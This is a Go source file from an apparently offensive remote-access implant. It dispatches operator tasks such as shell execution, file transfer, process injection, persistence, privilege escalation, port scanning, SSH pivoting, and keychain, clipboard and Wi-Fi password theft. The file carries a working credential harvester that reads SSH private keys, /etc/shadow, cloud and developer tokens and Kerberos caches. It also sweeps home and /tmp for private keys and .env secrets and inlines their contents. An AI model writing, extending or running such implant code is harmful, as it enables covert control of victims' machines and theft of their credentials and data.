package implant

import (
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"net"
	"net/http"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"rangoon/internal/config"
	"rangoon/internal/protocol"
)

const (
	execTimeout           = 60 * time.Second
	maxReadBytes          = 8 << 20 // 8 MiB per read task
	maxDownloadChunkBytes = 1 << 20 // 1 MiB hard cap per chunk task
)

// Execute runs a task and returns its result. The agent pointer is only
// used by "sleep" to adjust the beacon interval.
func Execute(t protocol.Task, a *agent) protocol.Result {
	res := protocol.Result{TaskID: t.ID}

	data, err := dispatch(t, a)
	if err != nil {
		res.Error = err.Error()
	} else {
		res.Data = data
	}
	return res
}

func dispatch(t protocol.Task, a *agent) (string, error) {
	switch t.Cmd {
	case "info", "sysinfo":
		return formatMeta(collectMeta(a)), nil
	case "exec":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("exec: no program given")
		}
		return runCmd(t.Args[0], t.Args[1:]...)
	case "shell":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("shell: no command line given")
		}
		return runCmd("/bin/sh", "-c", strings.Join(t.Args, " "))
	case "ps", "processes":
		return runCmd("ps", "-axo", "pid=,ppid=,user=,comm=")
	case "ls":
		path := "."
		if len(t.Args) > 0 {
			path = t.Args[0]
		}
		return listDir(path)
	case "cd":
		if len(t.Args) != 1 {
			return "", fmt.Errorf("cd: want exactly one path")
		}
		if err := os.Chdir(t.Args[0]); err != nil {
			return "", err
		}
		return os.Getwd()
	case "read":
		if len(t.Args) != 1 {
			return "", fmt.Errorf("read: want exactly one path")
		}
		return readFile(t.Args[0])
	case "download_chunk":
		if len(t.Args) != 3 {
			return "", fmt.Errorf("download_chunk: want <path> <offset> <size>")
		}
		return readFileChunk(t.Args[0], t.Args[1], t.Args[2])
	case "write":
		if len(t.Args) != 2 {
			return "", fmt.Errorf("write: want <path> <b64data>")
		}
		return writeFile(t.Args[0], t.Args[1])
	case "upload_chunk":
		if len(t.Args) != 5 {
			return "", fmt.Errorf("upload_chunk: want <path> <offset> <total> <mode> <b64data>")
		}
		return writeFileChunk(t.Args[0], t.Args[1], t.Args[2], t.Args[3], t.Args[4])
	case "rm":
		if len(t.Args) != 1 {
			return "", fmt.Errorf("rm: want exactly one path")
		}
		if err := os.RemoveAll(t.Args[0]); err != nil {
			return "", err
		}
		return "removed " + t.Args[0], nil
	case "sleep":
		return adjustSleep(t.Args, a)
	case "rspawnto":
		return rspawnToCommand(a, t.Args)
	case "rspawn":
		return rspawnCommand(a, t.Args)
	case "rinject":
		return rinjectCommand(a, t.Args)
	case "env":
		return strings.Join(os.Environ(), "\n"), nil
	case "whoami":
		return currentIdentity(), nil
	case "pwd":
		return os.Getwd()
	case "find":
		root := "."
		if len(t.Args) > 0 {
			root = t.Args[0]
		}
		pattern := ""
		if len(t.Args) > 1 {
			pattern = t.Args[1]
		}
		return findFiles(root, pattern)
	case "netstat":
		return runCmd("netstat", "-an")
	case "interfaces":
		return listInterfaces()
	case "routes":
		return runCmd("netstat", "-rn")
	case "disk_usage":
		return runCmd("df", "-h")
	case "service_status":
		if len(t.Args) != 1 {
			return "", fmt.Errorf("service_status: want <service>")
		}
		return serviceStatus(t.Args[0])
	case "portscan":
		if len(t.Args) < 2 {
			return "", fmt.Errorf("portscan: want <host> <ports...>")
		}
		return portScan(t.Args[0], t.Args[1:])
	case "creds":
		return collectCreds()
	case "get":
		if len(t.Args) != 2 {
			return "", fmt.Errorf("get: want <url> <path>")
		}
		return httpDownload(t.Args[0], t.Args[1])
	case "persist":
		name := ""
		remove := false
		for _, arg := range t.Args {
			if arg == "remove" {
				remove = true
			} else if name == "" {
				name = arg
			}
		}
		return persistInstall(name, remove)
	case "screenshot":
		return takeScreenshot()
	case "defenses":
		return checkDefenses()
	case "bof":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("bof: want <object-b64> [args-b64]")
		}
		argsB64 := ""
		if len(t.Args) > 1 {
			argsB64 = t.Args[1]
		}
		return loadAndRunBOF(t.Args[0], argsB64)
	case "wasm":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("wasm: want <module-b64> [args...]")
		}
		return runWASMModule(t.Args[0], t.Args[1:])
	case "macho":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("macho: want <binary-b64> [args...]")
		}
		return runMachOModule(t.Args[0], t.Args[1:])
	case "dylib":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("dylib: want <dylib-b64>")
		}
		return runDylibModule(t.Args[0])
	case "object":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("object: want <object-b64>")
		}
		data, err := base64.StdEncoding.DecodeString(t.Args[0])
		if err != nil {
			return "", fmt.Errorf("object: decode: %w", err)
		}
		return executeMachOObject(data, nil)
	case "payload":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("payload: want <payload-b64> [type]")
		}
		payloadType := ""
		if len(t.Args) > 1 {
			payloadType = t.Args[1]
		}
		return runPayload(t.Args[0], payloadType)
	case "jxa":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("jxa: script expected as single argument")
		}
		return runJXA(t.Args[0])
	case "osa":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("osa: script expected as single argument")
		}
		return runOSA(t.Args[0])
	case "askpass":
		return askpass(strings.Join(t.Args, " "))
	case "tcc":
		return tccEnumerate()
	case "keychain":
		return keychainInventory()
	case "keychain_find":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("keychain_find: want <service>")
		}
		return keychainFind(t.Args[0])
	case "clipboard":
		return clipboardRead()
	case "clipboard_watch":
		secs := 30
		if len(t.Args) > 0 {
			if v, err := strconv.Atoi(t.Args[0]); err == nil {
				secs = v
			}
		}
		return clipboardWatch(secs)
	case "persist_shellrc":
		return persistShellRC(strings.Join(t.Args, " "))
	case "privesc":
		return privesc()
	case "wifi":
		if len(t.Args) > 0 && t.Args[0] == "passwords" {
			return wifiPasswords()
		}
		return wifiList()
	case "browser_history":
		base := ""
		if len(t.Args) > 0 {
			base = t.Args[0]
		}
		return browserHistory(base)
	case "spotlight":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("spotlight: want a query")
		}
		return spotlightSearch(strings.Join(t.Args, " "))
	case "ps_net":
		return psNet()
	case "persist_list":
		return persistList()
	case "hostsweep":
		if len(t.Args) == 0 {
			return "", fmt.Errorf("hostsweep: want <base-prefix> or <cidr>")
		}
		return hostsweep(t.Args[0])
	case "rportfwd":
		if len(t.Args) != 3 {
			return "", fmt.Errorf("rportfwd: want <bind-port> <dest-host> <dest-port>")
		}
		return a.startRportfwd(t.Args[0], net.JoinHostPort(t.Args[1], t.Args[2]))
	case "rportfwdstop":
		if len(t.Args) != 1 {
			return "", fmt.Errorf("rportfwdstop: want <bind-port>")
		}
		return a.stopRportfwd(t.Args[0])
	case "link_tcp":
		return a.linkTCPCommand(t.Args)
	case "sshexec":
		if len(t.Args) < 4 {
			return "", fmt.Errorf("sshexec: want <host[:port]> <user> <key-path> <command...>")
		}
		return sshExec(t.Args[0], t.Args[1], t.Args[2], strings.Join(t.Args[3:], " "))
	default:
		return "", fmt.Errorf("unknown task %q", t.Cmd)
	}
}

func runCmd(prog string, args ...string) (string, error) {
	ctx, cancel := context.WithTimeout(context.Background(), execTimeout)
	defer cancel()

	out, err := exec.CommandContext(ctx, prog, args...).CombinedOutput()
	if err != nil {
		if len(out) > 0 {
			return string(out), fmt.Errorf("%v (partial output above)", err)
		}
		return "", err
	}
	return string(out), nil
}

func listDir(path string) (string, error) {
	entries, err := os.ReadDir(path)
	if err != nil {
		return "", err
	}
	var b strings.Builder
	for _, e := range entries {
		info, err := e.Info()
		if err != nil {
			continue
		}
		suffix := ""
		if e.IsDir() {
			suffix = "/"
		}
		fmt.Fprintf(&b, "%-12s %10d  %s%s\n", info.Mode(), info.Size(), e.Name(), suffix)
	}
	return b.String(), nil
}

func readFile(path string) (string, error) {
	st, err := os.Stat(path)
	if err != nil {
		return "", err
	}
	if st.Size() > maxReadBytes {
		return "", fmt.Errorf("file too large (%d bytes > %d cap)", st.Size(), maxReadBytes)
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	return base64.StdEncoding.EncodeToString(data), nil
}

type downloadChunkResult struct {
	Path   string `json:"path"`
	Offset int64  `json:"offset"`
	Size   int    `json:"size"`
	Data   string `json:"data"`
	EOF    bool   `json:"eof"`
	Total  int64  `json:"total,omitempty"`
}

type uploadChunkResult struct {
	Path   string `json:"path"`
	Offset int64  `json:"offset"`
	Size   int    `json:"size"`
	Total  int64  `json:"total"`
}

func readFileChunk(path, offsetArg, sizeArg string) (string, error) {
	offset, err := strconv.ParseInt(offsetArg, 10, 64)
	if err != nil || offset < 0 {
		return "", fmt.Errorf("download_chunk: bad offset %q", offsetArg)
	}
	size, err := strconv.Atoi(sizeArg)
	if err != nil || size <= 0 {
		return "", fmt.Errorf("download_chunk: bad size %q", sizeArg)
	}
	if size > maxDownloadChunkBytes {
		size = maxDownloadChunkBytes
	}

	f, err := os.Open(path)
	if err != nil {
		return "", err
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return "", err
	}
	if st.IsDir() {
		return "", fmt.Errorf("is a directory: %s", path)
	}

	buf := make([]byte, size)
	n, readErr := f.ReadAt(buf, offset)
	if readErr != nil && readErr != io.EOF {
		return "", readErr
	}
	buf = buf[:n]
	result := downloadChunkResult{
		Path:   path,
		Offset: offset,
		Size:   n,
		Data:   base64.StdEncoding.EncodeToString(buf),
		EOF:    readErr == io.EOF || offset+int64(n) >= st.Size(),
		Total:  st.Size(),
	}
	out, err := json.Marshal(result)
	if err != nil {
		return "", err
	}
	return string(out), nil
}

func writeFile(path, b64 string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return "", fmt.Errorf("bad base64: %w", err)
	}
	if err := os.WriteFile(path, data, 0o644); err != nil {
		return "", err
	}
	return fmt.Sprintf("wrote %d bytes to %s", len(data), path), nil
}

func writeFileChunk(path, offsetArg, totalArg, mode, b64 string) (string, error) {
	offset, err := strconv.ParseInt(offsetArg, 10, 64)
	if err != nil || offset < 0 {
		return "", fmt.Errorf("upload_chunk: bad offset %q", offsetArg)
	}
	total, err := strconv.ParseInt(totalArg, 10, 64)
	if err != nil || total < 0 {
		return "", fmt.Errorf("upload_chunk: bad total %q", totalArg)
	}
	data, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return "", fmt.Errorf("upload_chunk: bad base64: %w", err)
	}
	if len(data) > maxDownloadChunkBytes {
		return "", fmt.Errorf("upload_chunk: chunk too large (%d > %d)", len(data), maxDownloadChunkBytes)
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil && filepath.Dir(path) != "." {
		return "", err
	}
	flags := os.O_CREATE | os.O_WRONLY
	if offset == 0 || mode == "create" {
		flags |= os.O_TRUNC
	}
	f, err := os.OpenFile(path, flags, 0o644)
	if err != nil {
		return "", err
	}
	_, err = f.WriteAt(data, offset)
	closeErr := f.Close()
	if err == nil {
		err = closeErr
	}
	if err != nil {
		return "", err
	}
	out, err := json.Marshal(uploadChunkResult{
		Path:   path,
		Offset: offset,
		Size:   len(data),
		Total:  total,
	})
	if err != nil {
		return "", err
	}
	return string(out), nil
}

func adjustSleep(args []string, a *agent) (string, error) {
	if len(args) == 0 {
		return "", fmt.Errorf("sleep: want <sec> [jitter]")
	}
	sec, err := strconv.Atoi(args[0])
	if err != nil || sec <= 0 {
		return "", fmt.Errorf("sleep: bad seconds %q", args[0])
	}
	jitter := -1.0
	if len(args) > 1 {
		jitter, err = parseJitterValue(args[1])
		if err != nil {
			return "", fmt.Errorf("sleep: bad jitter %q", args[1])
		}
	}

	a.mu.Lock()
	a.sleep = time.Duration(sec) * time.Second
	if jitter >= 0 {
		a.jitter = jitter
	}
	j := a.jitter
	a.mu.Unlock()

	return fmt.Sprintf("sleep set to %ss (jitter %d%%)", args[0], int(j*100+0.5)), nil
}

func parseJitterValue(raw string) (float64, error) {
	s := strings.TrimSuffix(strings.TrimSpace(raw), "%")
	jitter, err := strconv.ParseFloat(s, 64)
	if err != nil {
		return 0, err
	}
	if strings.ContainsAny(s, ".eE") {
		if jitter < 0 || jitter > 1 {
			return 0, fmt.Errorf("jitter out of range")
		}
		return jitter, nil
	}
	if jitter > 100 {
		return 0, fmt.Errorf("jitter out of range")
	}
	if jitter >= 1 {
		jitter = jitter / 100
	}
	if jitter < 0 || jitter > 1 {
		return 0, fmt.Errorf("jitter out of range")
	}
	return jitter, nil
}

func collectMeta(a *agent) *protocol.Meta {
	m := &protocol.Meta{
		OS:        runtime.GOOS,
		Arch:      runtime.GOARCH,
		PID:       strconv.Itoa(os.Getpid()),
		GoVersion: runtime.Version(),
		Version:   config.Version,
	}
	if h, err := os.Hostname(); err == nil {
		m.Hostname = h
	}
	if u, err := user.Current(); err == nil {
		m.Username = u.Username
		m.UID = u.Uid
		m.GID = u.Gid
	} else {
		m.Username = os.Getenv("USER")
	}
	if wd, err := os.Getwd(); err == nil {
		m.CWD = wd
	}

	buf := make([]byte, 8)
	if _, err := rand.Read(buf); err == nil {
		m.ID = fmt.Sprintf("%x", buf)
	}
	if a != nil {
		a.mu.Lock()
		if a.sid != "" {
			m.ID = a.sid
		}
		m.SleepSec = int(a.sleep / time.Second)
		m.Jitter = fmt.Sprintf("%d%%", int(a.jitter*100+0.5))
		a.mu.Unlock()
	}

	var addrs []string
	if ifaces, err := net.Interfaces(); err == nil {
		for _, ifc := range ifaces {
			addrList, err := ifc.Addrs()
			if err != nil {
				continue
			}
			for _, addr := range addrList {
				if ip := metadataIPString(addr.String()); ip != "" {
					addrs = append(addrs, ip)
				}
			}
		}
	}
	m.Addrs = strings.Join(addrs, ", ")
	return m
}

func metadataIPString(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return ""
	}
	if ip, _, err := net.ParseCIDR(raw); err == nil {
		return ip.String()
	}
	if i := strings.IndexByte(raw, '/'); i > 0 {
		return raw[:i]
	}
	return raw
}

func formatMeta(m *protocol.Meta) string {
	return fmt.Sprintf("id=%s\nhost=%s\nuser=%s (uid=%s gid=%s)\nos=%s/%s\npid=%s\ncwd=%s\ngo=%s\nsleep=%ds jitter=%s\naddrs=%s",
		m.ID, m.Hostname, m.Username, m.UID, m.GID, m.OS, m.Arch, m.PID, m.CWD, m.GoVersion, m.SleepSec, m.Jitter, m.Addrs)
}

func currentUsername() string {
	if u, err := user.Current(); err == nil && strings.TrimSpace(u.Username) != "" {
		return u.Username
	}
	if v := strings.TrimSpace(os.Getenv("USER")); v != "" {
		return v
	}
	if v := strings.TrimSpace(os.Getenv("LOGNAME")); v != "" {
		return v
	}
	return strconv.Itoa(os.Geteuid())
}

func currentIdentity() string {
	username := currentUsername()
	uid := os.Getuid()
	euid := os.Geteuid()
	gid := os.Getgid()
	egid := os.Getegid()

	groupLabels, groupNames := currentGroupLabels()
	privilege := currentPrivilegeLabel(euid, groupNames)

	var b strings.Builder
	fmt.Fprintf(&b, "%-12s %s\n", "username", username)
	fmt.Fprintf(&b, "%-12s %d/%d\n", "uid/euid", uid, euid)
	fmt.Fprintf(&b, "%-12s %d/%d\n", "gid/egid", gid, egid)
	if len(groupLabels) > 0 {
		fmt.Fprintf(&b, "%-12s %s\n", "groups", strings.Join(groupLabels, ", "))
	}
	fmt.Fprintf(&b, "%-12s %s", "privilege", privilege)
	return b.String()
}

func currentGroupLabels() ([]string, map[string]bool) {
	groupIDs, err := os.Getgroups()
	if err != nil {
		return nil, nil
	}
	labels := make([]string, 0, len(groupIDs))
	names := make(map[string]bool, len(groupIDs))
	for _, gid := range groupIDs {
		id := strconv.Itoa(gid)
		label := id
		if g, err := user.LookupGroupId(id); err == nil {
			name := strings.TrimSpace(g.Name)
			if name != "" {
				label = fmt.Sprintf("%s(%s)", name, id)
				names[strings.ToLower(name)] = true
			}
		}
		labels = append(labels, label)
	}
	sort.Strings(labels)
	return labels, names
}

func currentPrivilegeLabel(euid int, groupNames map[string]bool) string {
	if euid == 0 {
		return "root"
	}
	for _, name := range []string{"admin", "sudo", "wheel"} {
		if groupNames[name] {
			return "admin/sudo-capable"
		}
	}
	return "standard user"
}

func listInterfaces() (string, error) {
	ifaces, err := net.Interfaces()
	if err != nil {
		return "", err
	}
	var b strings.Builder
	for _, ifc := range ifaces {
		fmt.Fprintf(&b, "%s flags=%s mtu=%d\n", ifc.Name, ifc.Flags, ifc.MTU)
		addrs, err := ifc.Addrs()
		if err != nil {
			continue
		}
		for _, addr := range addrs {
			fmt.Fprintf(&b, "  %s\n", addr.String())
		}
	}
	return b.String(), nil
}

func serviceStatus(name string) (string, error) {
	switch runtime.GOOS {
	case "linux":
		return runCmd("systemctl", "status", "--no-pager", "--", name)
	case "darwin":
		return runCmd("launchctl", "print", "system/"+name)
	default:
		return "", fmt.Errorf("service_status unsupported on %s", runtime.GOOS)
	}
}

// ------------------------------------------------------------------ */
/* file hunting                                                         */
/* ------------------------------------------------------------------ */

const findLimit = 10000

func findFiles(root, pattern string) (string, error) {
	var b strings.Builder
	count := 0

	err := filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return nil // skip unreadable dirs, keep walking
		}
		if count >= findLimit {
			return fs.SkipAll
		}
		if d.IsDir() {
			return nil
		}
		if pattern != "" {
			matched, _ := filepath.Match(pattern, d.Name())
			if !matched {
				return nil
			}
		}
		info, err := d.Info()
		if err != nil {
			return nil
		}
		fmt.Fprintf(&b, "%10d  %s\n", info.Size(), path)
		count++
		return nil
	})
	if err != nil {
		return "", err
	}
	if count == 0 {
		return "no matches", nil
	}
	return fmt.Sprintf("%d matches:\n%s", count, b.String()), nil
}

// ------------------------------------------------------------------ */
/* network recon                                                        */
/* ------------------------------------------------------------------ */

func parsePorts(specs []string) ([]int, error) {
	seen := make(map[int]bool)
	var out []int

	for _, spec := range specs {
		for _, part := range strings.Split(spec, ",") {
			part = strings.TrimSpace(part)
			if part == "" {
				continue
			}
			if lo, hi, ok := strings.Cut(part, "-"); ok {
				l, err1 := strconv.Atoi(lo)
				h, err2 := strconv.Atoi(hi)
				if err1 != nil || err2 != nil || l < 1 || h > 65535 || l > h {
					return nil, fmt.Errorf("bad port range %q", part)
				}
				for p := l; p <= h; p++ {
					if !seen[p] {
						seen[p] = true
						out = append(out, p)
					}
				}
			} else {
				p, err := strconv.Atoi(part)
				if err != nil || p < 1 || p > 65535 {
					return nil, fmt.Errorf("bad port %q", part)
				}
				if !seen[p] {
					seen[p] = true
					out = append(out, p)
				}
			}
		}
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no ports to scan")
	}
	return out, nil
}

// portScan is a concurrent TCP connect scan (open = handshake completes).
func portScan(host string, specs []string) (string, error) {
	ports, err := parsePorts(specs)
	if err != nil {
		return "", err
	}

	var (
		wg   sync.WaitGroup
		mu   sync.Mutex
		open []int
		sem  = make(chan struct{}, 256)
	)

	for _, p := range ports {
		wg.Add(1)
		go func(port int) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()

			conn, err := net.DialTimeout("tcp",
				net.JoinHostPort(host, strconv.Itoa(port)), 2*time.Second)
			if err != nil {
				return
			}
			conn.Close()
			mu.Lock()
			open = append(open, port)
			mu.Unlock()
		}(p)
	}
	wg.Wait()

	if len(open) == 0 {
		return fmt.Sprintf("%s: 0/%d open (scanned %d ports)", host, len(ports), len(ports)), nil
	}
	sort.Ints(open)
	strs := make([]string, len(open))
	for i, p := range open {
		strs[i] = strconv.Itoa(p)
	}
	return fmt.Sprintf("%s: %d/%d open: %s", host, len(open), len(ports), strings.Join(strs, ", ")), nil
}

// ------------------------------------------------------------------ */
/* unix credential discovery                                            */
/* ------------------------------------------------------------------ */

func isPrivateKeyName(name string) bool {
	l := strings.ToLower(name)
	// exact well-known SSH key names, or id_<anything> with no extension
	switch l {
	case "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519":
		return true
	}
	return (strings.HasPrefix(l, "id_") && !strings.Contains(l, ".")) ||
		strings.HasSuffix(l, ".pem") || strings.HasSuffix(l, ".key")
}

// mostlyPrintable guards against inlining binary blobs.
func mostlyPrintable(s string) bool {
	sample := s
	if len(sample) > 4096 {
		sample = sample[:4096]
	}
	if sample == "" {
		return false
	}
	printable := 0
	for _, r := range sample {
		if r == '\n' || r == '\t' || r == '\r' || (r >= 0x20 && r < 0x7f) {
			printable++
		}
	}
	return float64(printable)/float64(len(sample)) > 0.9
}

func inlineFile(b *strings.Builder, path string, maxBytes int64) {
	st, err := os.Stat(path)
	if err != nil || st.Size() > maxBytes {
		return
	}
	data, err := os.ReadFile(path)
	if err != nil {
		return
	}
	s := string(data)
	if !mostlyPrintable(s) {
		return
	}
	fmt.Fprintf(b, "----- %s -----\n%s\n-------------------\n", path, s)
}

// collectCreds enumerates Unix credential artifacts across categories -
// SSH, Kerberos, cloud CLIs, dev tooling, databases, VPN configs, system
// files - then runs a home-wide + /tmp hunt for key material and secrets
// stored outside the standard locations.
func collectCreds() (string, error) {
	home, _ := os.UserHomeDir()
	var b strings.Builder
	reported := make(map[string]bool)

	// reportEntry prints one artifact and remembers it for hunt dedup;
	// inlineMax == 0 lists the path only (binary or huge).
	reportEntry := func(tag, p string, inlineMax int64) {
		st, err := os.Stat(p)
		if err != nil {
			return
		}
		reported[p] = true
		fmt.Fprintf(&b, "[%s] %s (%d bytes)\n", tag, p, st.Size())
		if inlineMax > 0 {
			inlineFile(&b, p, inlineMax)
		}
	}

	// SSH: private keys inline, config inline (may point at keys elsewhere)
	if entries, err := os.ReadDir(filepath.Join(home, ".ssh")); err == nil {
		for _, e := range entries {
			if e.IsDir() || e.Name() == "known_hosts" {
				continue
			}
			p := filepath.Join(home, ".ssh", e.Name())
			reported[p] = true
			fmt.Fprintf(&b, "[ssh] %s\n", p)
			if isPrivateKeyName(e.Name()) || e.Name() == "config" {
				inlineFile(&b, p, 16<<10)
			}
		}
	}

	// Kerberos
	for _, pat := range []string{
		"/tmp/krb5cc_*",
		filepath.Join(home, "krb5cc_*"),
	} {
		if matches, _ := filepath.Glob(pat); matches != nil {
			for _, p := range matches {
				reported[p] = true
				fmt.Fprintf(&b, "[krb] %s (binary ccache - fetch with 'read')\n", p)
			}
		}
	}
	if c := os.Getenv("KRB5CCNAME"); c != "" {
		fmt.Fprintf(&b, "[krb] KRB5CCNAME=%s\n", c)
	}

	// cloud CLIs / containers
	catalog := []struct {
		tag string
		rel string
		max int64
	}{
		{"cloud", ".aws/credentials", 8 << 10},
		{"cloud", ".kube/config", 32 << 10},
		{"cloud", ".config/gcloud/application_default_credentials.json", 8 << 10},
		{"cloud", ".azure/msal_token_cache.json", 16 << 10},
		{"cloud", ".azure/accessTokens.json", 8 << 10},
		{"cloud", ".terraform.d/credentials.tfrc.json", 8 << 10},
		{"dev", ".docker/config.json", 8 << 10},
		{"dev", ".git-credentials", 8 << 10},
		{"dev", ".gitconfig", 4 << 10},
		{"dev", ".netrc", 4 << 10},
		{"dev", ".npmrc", 4 << 10},
		{"dev", ".pypirc", 4 << 10},
		{"dev", ".gem/credentials", 4 << 10},
		{"dev", ".cargo/credentials.toml", 4 << 10},
		{"dev", ".config/gh/hosts.yml", 8 << 10},
		{"dev", ".config/github-copilot/hosts.json", 8 << 10},
		{"dev", ".config/github-copilot/apps.json", 8 << 10},
		{"db", ".pgpass", 4 << 10},
		{"db", ".my.cnf", 4 << 10},
	}
	for _, c := range catalog {
		reportEntry(c.tag, filepath.Join(home, filepath.FromSlash(c.rel)), c.max)
	}

	// gcloud: sqlite token stores (list only) + legacy token files
	for _, pat := range []string{
		filepath.Join(home, ".config", "gcloud", "credentials.db"),
		filepath.Join(home, ".config", "gcloud", "access_tokens.db"),
		filepath.Join(home, ".config", "gcloud", "legacy_credentials", "*", "access_token"),
	} {
		if matches, _ := filepath.Glob(pat); matches != nil {
			for _, p := range matches {
				reportEntry("cloud", p, 4<<10)
			}
		}
	}

	// system files (readable when running as root on a real target)
	for _, s := range []struct {
		tag, p string
		max    int64
	}{
		{"sys", "/etc/shadow", 16 << 10},
		{"sys", "/etc/krb5.keytab", 0},
		{"sys", "/etc/ipsec.secrets", 4 << 10},
	} {
		reportEntry(s.tag, s.p, s.max)
	}
	if matches, _ := filepath.Glob("/etc/wireguard/*.conf"); matches != nil {
		for _, p := range matches {
			reportEntry("vpn", p, 8<<10)
		}
	}

	// shell histories (listing only - can be huge; fetch with 'read')
	for _, h := range []string{".zsh_history", ".bash_history"} {
		p := filepath.Join(home, h)
		if st, err := os.Stat(p); err == nil {
			fmt.Fprintf(&b, "[hist] %s (%d bytes)\n", p, st.Size())
		}
	}

	huntOut, huntFound := huntPrivateKeys(home, reported)
	if huntFound > 0 {
		fmt.Fprintf(&b, "\n[hunt] home-wide hunt: %d additional credential file(s) outside standard locations\n", huntFound)
		b.WriteString(huntOut)
	}

	if b.Len() == 0 {
		return "no credential artifacts found", nil
	}
	return b.String(), nil
}

var pemKeyMarkers = []string{
	"-----BEGIN OPENSSH PRIVATE KEY-----",
	"-----BEGIN RSA PRIVATE KEY-----",
	"-----BEGIN EC PRIVATE KEY-----",
	"-----BEGIN DSA PRIVATE KEY-----",
	"-----BEGIN PRIVATE KEY-----", // PKCS#8
	"-----BEGIN ENCRYPTED PRIVATE KEY-----",
	"PuTTY-User-KeyFile-",
	"PuTTY-User-Key-File-",
}

// dirs not worth walking: huge dependency/cache trees, or system-owned
var huntSkipDirs = map[string]bool{
	"Library": true, "node_modules": true, ".git": true, ".cache": true,
	".npm": true, ".Trash": true, "go": true, ".vscode": true,
	".docker": true, "Caches": true, "site-packages": true,
	"__pycache__": true, "virtenv": true, "venv": true, ".venv": true,
	".gradle": true, ".m2": true, ".cargo": true, ".rustup": true,
	".ollama": true, "target": true, ".pub-cache": true,
}

const (
	huntMaxFiles  = 200000
	huntSniffSize = 64 << 10 // only content-check files up to 64 KiB
)

// extensions never content-sniffed: media, archives, binaries - the bulk
// of any home directory and never text key material
var sniffSkipExt = map[string]bool{
	".png": true, ".jpg": true, ".jpeg": true, ".gif": true, ".bmp": true,
	".icns": true, ".tiff": true, ".webp": true, ".svg": true, ".heic": true,
	".mp3": true, ".mp4": true, ".mov": true, ".avi": true, ".mkv": true,
	".wav": true, ".flac": true, ".aiff": true,
	".zip": true, ".tar": true, ".gz": true, ".tgz": true, ".bz2": true,
	".xz": true, ".7z": true, ".rar": true, ".dmg": true, ".iso": true, ".pkg": true,
	".pdf": true, ".doc": true, ".docx": true, ".xls": true, ".xlsx": true,
	".ppt": true, ".pptx": true,
	".dylib": true, ".so": true, ".a": true, ".o": true, ".bin": true,
	".woff": true, ".woff2": true, ".ttf": true, ".otf": true,
	".class": true, ".jar": true, ".pyc": true, ".mo": true,
	".db": true, ".sqlite": true, ".realm": true,
}

// looksLikeKeyContent checks the file head for PEM/PPK markers.
func looksLikeKeyContent(path string) bool {
	f, err := os.Open(path)
	if err != nil {
		return false
	}
	defer f.Close()

	buf := make([]byte, 512)
	n, _ := f.Read(buf)
	head := string(buf[:n])
	for _, m := range pemKeyMarkers {
		if strings.Contains(head, m) {
			return true
		}
	}
	return false
}

// huntPrivateKeys walks home and /tmp for private-key material matched by
// filename pattern OR content marker - catches keys saved to Desktop,
// Documents, or dropped in /tmp. already-reported paths are skipped.
func huntPrivateKeys(home string, reported map[string]bool) (string, int) {
	var b strings.Builder
	found, scanned := 0, 0

	roots := []string{home, "/tmp"}
	for i, root := range roots {
		// WalkDir does not follow symlinks, and on macOS /tmp -> /private/tmp
		if resolved, err := filepath.EvalSymlinks(root); err == nil {
			roots[i] = resolved
		}
	}

	for _, root := range roots {
		limitHit := false
		_ = filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
			if err != nil {
				// unreadable dirs (e.g. TCC-protected Desktop/Documents)
				if d == nil || d.IsDir() {
					fmt.Fprintf(&b, "[hunt] cannot read %s: %v\n", path, err)
				}
				return nil
			}
			if d.IsDir() {
				if path != root && huntSkipDirs[d.Name()] {
					return fs.SkipDir
				}
				return nil
			}
			if scanned >= huntMaxFiles {
				if !limitHit {
					limitHit = true
					fmt.Fprintf(&b, "[hunt] scan limit (%d files) reached under %s - results incomplete\n", huntMaxFiles, root)
				}
				return fs.SkipAll
			}
			scanned++

			info, err := d.Info()
			if err != nil || !info.Mode().IsRegular() || reported[path] {
				return nil
			}

			lower := strings.ToLower(d.Name())
			match := isPrivateKeyName(d.Name())
			if match && (strings.HasSuffix(lower, ".pem") || strings.HasSuffix(lower, ".key")) {
				// .pem/.key that lacks private-key markers is noise
				// (cert bundles, session tokens)
				match = looksLikeKeyContent(path)
			}
			inline := true
			if !match {
				switch {
				case strings.HasSuffix(lower, ".ovpn"),
					strings.HasSuffix(lower, ".tfvars"),
					(lower == ".env" || strings.HasPrefix(lower, ".env.")) && !strings.HasSuffix(lower, ".example") && !strings.HasSuffix(lower, ".sample"):
					// vpn configs (embedded keys) and dotenv/terraform secrets
					match = true
				case strings.HasSuffix(lower, ".tfstate"):
					// terraform state holds secrets but is huge - list only
					match = true
					inline = false
				}
			}
			if !match && info.Size() > 0 && info.Size() <= huntSniffSize &&
				!sniffSkipExt[strings.ToLower(filepath.Ext(d.Name()))] {
				match = looksLikeKeyContent(path)
			}
			if !match {
				return nil
			}

			found++
			fmt.Fprintf(&b, "[hunt] %s (%d bytes)\n", path, info.Size())
			if inline && info.Size() <= 16<<10 {
				inlineFile(&b, path, 16<<10)
			}
			return nil
		})
	}
	return b.String(), found
}

// ------------------------------------------------------------------ */
/* staging, persistence, misc                                           */
/* ------------------------------------------------------------------ */

